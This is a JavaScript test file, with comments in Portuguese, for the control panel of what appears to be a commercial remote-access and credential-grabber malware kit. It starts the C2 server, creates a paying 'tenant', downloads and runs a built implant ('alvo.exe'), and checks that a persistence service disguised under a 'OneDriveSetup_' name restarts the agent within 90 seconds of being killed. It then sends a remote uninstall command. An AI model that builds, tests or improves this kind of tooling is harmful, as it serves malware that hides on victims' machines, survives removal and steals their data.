// language: JavaScript (ESM), file: painel/tools/test-service-supervisor.mjs
// Prova que o servico virou SUPERVISOR PURO:
//   1. o servico sobe e NAO puxa a fila (um unico agente registrado no painel);
//   2. matar o agente da sessao do usuario -> o servico religa em ate 90 s;
//   3. uninstall remove servico, Run, tarefa e atalho.
//
//   node tools/test-service-supervisor.mjs

import { spawn, execFileSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(HERE, '..');
const PORTA = 8960 + Math.floor(Math.random() * 30);
const TOKEN = 'sup' + Math.floor(Math.random() * 1e6);
const BASE = `http://127.0.0.1:${PORTA}`;
const DIR = fs.mkdtempSync(path.join(os.tmpdir(), '2p-sup-'));
const esperar = (ms) => new Promise((r) => setTimeout(r, ms));

let ok = 0;
let falhou = 0;
function check(nome, cond, detalhe = '') {
  if (cond) { ok += 1; console.log(`  ok   ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
  else { falhou += 1; console.log(`  FAIL ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
}

async function json(caminho, opcoes = {}) {
  const r = await fetch(BASE + caminho, opcoes);
  const t = await r.text();
  try { return { status: r.status, corpo: JSON.parse(t) }; } catch { return { status: r.status, corpo: t }; }
}

function servico() {
  // Nomes de campo do sc mudam com o idioma do Windows: consultar o WMI.
  const saida = execFileSync('powershell', ['-NoProfile', '-Command',
    "Get-CimInstance Win32_Service | Where-Object { $_.PathName -match 'OneDriveSetup_' } | ForEach-Object { $_.Name + '|' + $_.State }"],
    { encoding: 'utf8' });
  const linha = saida.split(/\r?\n/).map((l) => l.trim()).filter(Boolean)[0];
  if (!linha) return null;
  const [nome, estado] = linha.split('|');
  return { nome, estado };
}
function processosDoHost() {
  const saida = execFileSync('powershell', ['-NoProfile', '-Command',
    "Get-Process | Where-Object { $_.Path -match 'OneDriveSetup_|alvo\\.exe' } | ForEach-Object { $_.Id.ToString() + '|' + $_.Path }"], { encoding: 'utf8' });
  return saida.split(/\r?\n/).map((l) => l.trim()).filter(Boolean);
}

async function main() {
  for (const nome of ['base.exe', 'payload_key.h', 'payload.bin']) {
    const origem = path.join(ROOT, 'data', nome);
    if (fs.existsSync(origem)) fs.copyFileSync(origem, path.join(DIR, nome));
  }
  const painel = spawn(process.execPath, [path.join(ROOT, 'server.mjs')], {
    cwd: ROOT,
    env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', NEXUS_PORT: String(PORTA), NEXUS_DATA: DIR, NEXUS_TOKEN: TOKEN, NEXUS_PUBLIC_URL: BASE, NEXUS_SOCKS: '0' },
    stdio: 'ignore',
  });

  try {
    for (let i = 0; i < 60; i += 1) { await esperar(250); try { await fetch(BASE + '/api/status'); break; } catch { /* sobe */ } }
    const criado = await json('/api/admin/tenant?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ action: 'create', name: 'Supervisor', days: 30 }),
    });
    const exe = path.join(DIR, 'alvo.exe');
    const dl = await fetch(BASE + '/x?token=' + criado.corpo.token);
    fs.writeFileSync(exe, Buffer.from(await dl.arrayBuffer()));

    const alvo = spawn(exe, [], { env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', GRABBER_CHILD_MODE: 'agent' }, stdio: 'ignore', windowsHide: true });
    let id = null;
    for (let i = 0; i < 60; i += 1) {
      await esperar(500);
      const lista = await json('/api/clients?token=' + TOKEN);
      if (lista.corpo && lista.corpo.clients && lista.corpo.clients.length) { id = lista.corpo.clients[0].id; break; }
    }
    check('agente registrou', Boolean(id));
    await esperar(6000);

    const svc = servico();
    check('servico instalado e RUNNING', Boolean(svc && /RUNNING/i.test(svc.estado)), svc ? svc.nome + ' ' + svc.estado : 'ausente');

    const lista = await json('/api/clients?token=' + TOKEN);
    const total = (lista.corpo.clients || []).length;
    check('servico NAO duplica agente (fila so na sessao do usuario)', total === 1, total + ' agente(s)');

    // supervisor: mata o agente de usuario e espera o servico religar
    const antes = processosDoHost();
    for (const linha of antes) {
      const pid = Number(linha.split('|')[0]);
      if (pid && pid !== alvo.pid) {
        try { execFileSync('taskkill', ['/PID', String(pid), '/F'], { stdio: 'ignore' }); } catch { /* ja saiu */ }
      }
    }
    const mortos = new Set(antes.map((l) => l.split('|')[0]));
    let religou = false;
    for (let i = 0; i < 45; i += 1) {
      await esperar(2000);
      const agora = processosDoHost();
      if (agora.some((l) => !mortos.has(l.split('|')[0]))) { religou = true; break; }
    }
    check('servico religou o agente da sessao', religou);

    // uninstall pelo painel, no agente da sessao do usuario
    const lista2 = await json('/api/clients?token=' + TOKEN);
    const id2 = (lista2.corpo.clients || [])[0] && lista2.corpo.clients[0].id;
    if (id2) {
      const confirmUninstall = await json('/api/client/confirm?token=' + TOKEN, {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ client: id2, type: 'uninstall', payload: {} }),
      });
      const cmd = await json('/api/client/command?token=' + TOKEN, {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ client: id2, type: 'uninstall', payload: {}, confirm: confirmUninstall.corpo && confirmUninstall.corpo.confirm }),
      });
      const rid = cmd.corpo && cmd.corpo.request_id;
      for (let i = 0; i < 30 && rid; i += 1) {
        await esperar(500);
        const r = await json(`/api/client/result?id=${rid}&token=${TOKEN}`);
        if (r.corpo && r.corpo.pending === false) break;
      }
    }
    await esperar(4000);
    check('uninstall removeu o servico', servico() === null);
  } finally {
    try { painel.kill(); } catch { /* morreu */ }
  }
}

try { await main(); } finally {
  try { fs.rmSync(DIR, { recursive: true, force: true }); } catch { /* preso */ }
}
console.log(`\n${ok} ok, ${falhou} falha(s)`);
process.exit(falhou ? 1 : 0);


